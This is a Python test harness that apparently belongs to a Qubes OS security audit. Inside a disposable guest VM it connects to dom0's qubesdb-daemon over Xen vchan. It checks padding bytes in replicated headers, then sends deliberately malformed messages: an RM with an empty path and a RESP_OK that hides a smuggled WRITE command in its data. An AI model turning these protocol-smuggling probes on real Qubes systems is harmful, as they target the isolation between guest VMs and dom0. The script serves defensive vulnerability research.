#!/usr/bin/env python3
"""
Guest-side raw Xen vchan client for Trace 44 (runs inside throwaway t44-qdb-vm):
  - tap_11322:   Connects to dom0 qubesdb-daemon on Xen vchan port 111, completes
                 initial MULTIREAD sync, then inspects the raw 72-byte replicated
                 QDB_CMD_WRITE header sent by dom0 (#11322 post-NUL + padding check).
  - pass2_q1_q2: Exercises Pass-2 Q1 (QDB_CMD_RM with empty path "") and Q2
                 (QDB_RESP_OK carrying data_len > 0 smuggled QDB_CMD_WRITE) over
                 live Xen vchan against dom0's qubesdb-daemon.
"""
import ctypes
import struct
import sys
import time

TYPE_NAMES = {
    0: "QDB_CMD_READ",
    1: "QDB_CMD_WRITE",
    2: "QDB_CMD_MULTIREAD",
    3: "QDB_CMD_LIST",
    4: "QDB_CMD_RM",
    5: "QDB_CMD_WATCH",
    6: "QDB_CMD_UNWATCH",
    7: "QDB_RESP_OK",
    8: "QDB_RESP_ERROR_NOENT",
    9: "QDB_RESP_ERROR",
    10: "QDB_RESP_READ",
    11: "QDB_RESP_MULTIREAD",
    12: "QDB_RESP_LIST",
    13: "QDB_RESP_WATCH",
}

LIB = None
LIBNAME = None
for name in ("libvchan-xen.so.1", "libvchan-xen.so", "libvchan.so.1", "libvchan.so"):
    try:
        LIB = ctypes.CDLL(name)
        LIBNAME = name
        break
    except OSError:
        continue
if LIB is None:
    print("FATAL: no libvchan found", flush=True)
    sys.exit(1)

LIB.libvchan_client_init.restype = ctypes.c_void_p
LIB.libvchan_client_init.argtypes = [ctypes.c_int, ctypes.c_int]
for fn in ("libvchan_recv", "libvchan_send", "libvchan_write", "libvchan_read"):
    getattr(LIB, fn).restype = ctypes.c_int
    getattr(LIB, fn).argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_int]
LIB.libvchan_data_ready.restype = ctypes.c_int
LIB.libvchan_data_ready.argtypes = [ctypes.c_void_p]
LIB.libvchan_is_open.restype = ctypes.c_int
LIB.libvchan_is_open.argtypes = [ctypes.c_void_p]
LIB.libvchan_close.restype = None
LIB.libvchan_close.argtypes = [ctypes.c_void_p]


def make_hdr(msg_type: int, path: bytes, data_len: int) -> bytes:
    assert len(path) < 64
    b = bytearray(72)
    b[0] = msg_type
    b[1 : 1 + len(path)] = path
    struct.pack_into("<I", b, 68, data_len)
    return bytes(b)


def vchan_send_all(ctrl, payload: bytes):
    off = 0
    while off < len(payload):
        chunk = payload[off:]
        r = LIB.libvchan_write(ctrl, chunk, len(chunk))
        if r <= 0:
            raise RuntimeError(f"libvchan_write returned {r}")
        off += r


def vchan_recv_exact(ctrl, n: int, timeout: float = 10.0) -> bytes:
    buf = ctypes.create_string_buffer(n)
    got = 0
    end = time.time() + timeout
    while got < n and time.time() < end:
        ready = LIB.libvchan_data_ready(ctrl)
        if ready > 0:
            want = min(n - got, ready)
            tmp = ctypes.create_string_buffer(want)
            r = LIB.libvchan_recv(ctrl, tmp, want)
            if r <= 0:
                raise EOFError("vchan closed during recv")
            buf[got : got + r] = tmp.raw[:r]
            got += r
        else:
            if LIB.libvchan_is_open(ctrl) != 1:
                raise EOFError("vchan disconnected")
            time.sleep(0.01)
    if got < n:
        raise TimeoutError(f"Timed out reading {n} bytes (got {got})")
    return buf.raw[:n]


def connect_and_initial_sync(prefix: str):
    ctrl = None
    for _ in range(30):
        ctrl = LIB.libvchan_client_init(0, 111)
        if ctrl:
            break
        time.sleep(0.1)
    if not ctrl:
        print(f"[{prefix}] FATAL: libvchan_client_init(0, 111) failed", flush=True)
        sys.exit(1)
    print(f"[{prefix}] connected to dom0 qubesdb vchan port 111 via {LIBNAME}", flush=True)

    # Initial sync: QDB_CMD_MULTIREAD with empty path (fully zeroed 72-byte header)
    vchan_send_all(ctrl, make_hdr(2, b"", 0))
    entries = 0
    while True:
        h = vchan_recv_exact(ctrl, 72, timeout=15.0)
        typ = h[0]
        path = h[1:65].split(b"\x00", 1)[0]
        dlen = struct.unpack_from("<I", h, 68)[0]
        if dlen:
            _ = vchan_recv_exact(ctrl, dlen, timeout=10.0)
        if typ == 11 and path == b"" and dlen == 0:
            tail = h[65:68]
            postnul = h[2:64]
            nz = sum(1 for x in postnul if x) + sum(1 for x in tail if x)
            print(
                f"[{prefix}] initial MULTIREAD sync done ({entries} entries); "
                f"end-sentinel postNUL+pad_nonzero={nz}/65 (dom0 remote_connected=1)",
                flush=True,
            )
            break
        entries += 1
    return ctrl


def run_tap_11322():
    ctrl = connect_and_initial_sync("VMTAP")
    print("[VMTAP] SYNC_READY", flush=True)
    deadline = time.time() + 30.0
    try:
        while time.time() < deadline:
            h = vchan_recv_exact(ctrl, 72, timeout=25.0)
            typ = h[0]
            path = h[1:65].split(b"\x00", 1)[0]
            dlen = struct.unpack_from("<I", h, 68)[0]
            val = vchan_recv_exact(ctrl, dlen, timeout=10.0) if dlen else b""
            tail = h[65:68]
            postnul = h[1 + len(path) + 1 : 64]
            total_unchecked = (62 - len(path)) + 3
            nz = sum(1 for x in postnul if x) + sum(1 for x in tail if x)
            print(
                f"[VMTAP] hdr type={typ}({TYPE_NAMES.get(typ, '?')}) path={path!r} dlen={dlen} val={val!r} "
                f"postNUL+pad_nonzero={nz}/{total_unchecked} rawhdr={h.hex()}",
                flush=True,
            )
            if typ in (1, 4):
                print("[VMTAP] GOT_REPLICATION_FRAME", flush=True)
                break
    finally:
        LIB.libvchan_close(ctrl)


def run_pass2_q1_q2():
    ctrl = connect_and_initial_sync("GUEST-VCHAN")
    try:
        # 1. Q1 over real Xen vchan: QDB_CMD_RM (type=4) with empty path ""
        vchan_send_all(ctrl, make_hdr(4, b"", 0))
        rh1 = vchan_recv_exact(ctrl, 72, timeout=5.0)
        r1_type = rh1[0]
        print(
            f"[GUEST-VCHAN] Q1 (CMD_RM path='') => dom0 replied type={r1_type} ({TYPE_NAMES.get(r1_type, '?')})",
            flush=True,
        )

        # 2. Control: valid QDB_CMD_WRITE + QDB_CMD_RM over real Xen vchan
        val = b"alive"
        vchan_send_all(ctrl, make_hdr(1, b"/pass2/rm-target", len(val)) + val)
        rw = vchan_recv_exact(ctrl, 72, timeout=5.0)
        vchan_send_all(ctrl, make_hdr(4, b"/pass2/rm-target", 0))
        rrm = vchan_recv_exact(ctrl, 72, timeout=5.0)
        print(
            f"[GUEST-VCHAN] Q1-valid-control (WRITE+RM /pass2/rm-target) => "
            f"write_reply={TYPE_NAMES.get(rw[0], '?')}({rw[0]}) rm_reply={TYPE_NAMES.get(rrm[0], '?')}({rrm[0]})",
            flush=True,
        )

        # 3. Q2 over real Xen vchan: QDB_RESP_OK (type=7) with non-zero data_len=79
        #    whose 79 "data" bytes are a complete QDB_CMD_WRITE /pass2/q2-smuggled = SMUGGLE
        smuggled_val = b"SMUGGLE"
        smuggled_msg = make_hdr(1, b"/pass2/q2-smuggled", len(smuggled_val)) + smuggled_val
        assert len(smuggled_msg) == 79
        ok_with_data = make_hdr(7, b"", len(smuggled_msg)) + smuggled_msg
        vchan_send_all(ctrl, ok_with_data)
        time.sleep(0.35)

        is_open = LIB.libvchan_is_open(ctrl)
        ready = LIB.libvchan_data_ready(ctrl) if is_open == 1 else 0
        extra_reply = "none"
        if is_open == 1 and ready >= 72:
            rh2 = vchan_recv_exact(ctrl, 72, timeout=2.0)
            extra_reply = f"{TYPE_NAMES.get(rh2[0], '?')}({rh2[0]})"
        print(
            f"[GUEST-VCHAN] Q2 (RESP_OK data_len=79 carrying CMD_WRITE /pass2/q2-smuggled=SMUGGLE) => "
            f"vchan_is_open={is_open} smuggled_reply={extra_reply}",
            flush=True,
        )
        print("[GUEST-VCHAN] Q2_DONE", flush=True)
        # Wait for dom0 to inspect DB before closing
        sys.stdin.readline()
    finally:
        LIB.libvchan_close(ctrl)


if __name__ == "__main__":
    mode = sys.argv[1]
    if mode == "tap_11322":
        run_tap_11322()
    elif mode == "pass2_q1_q2":
        run_pass2_q1_q2()
    else:
        raise SystemExit(f"Unknown mode: {mode}")
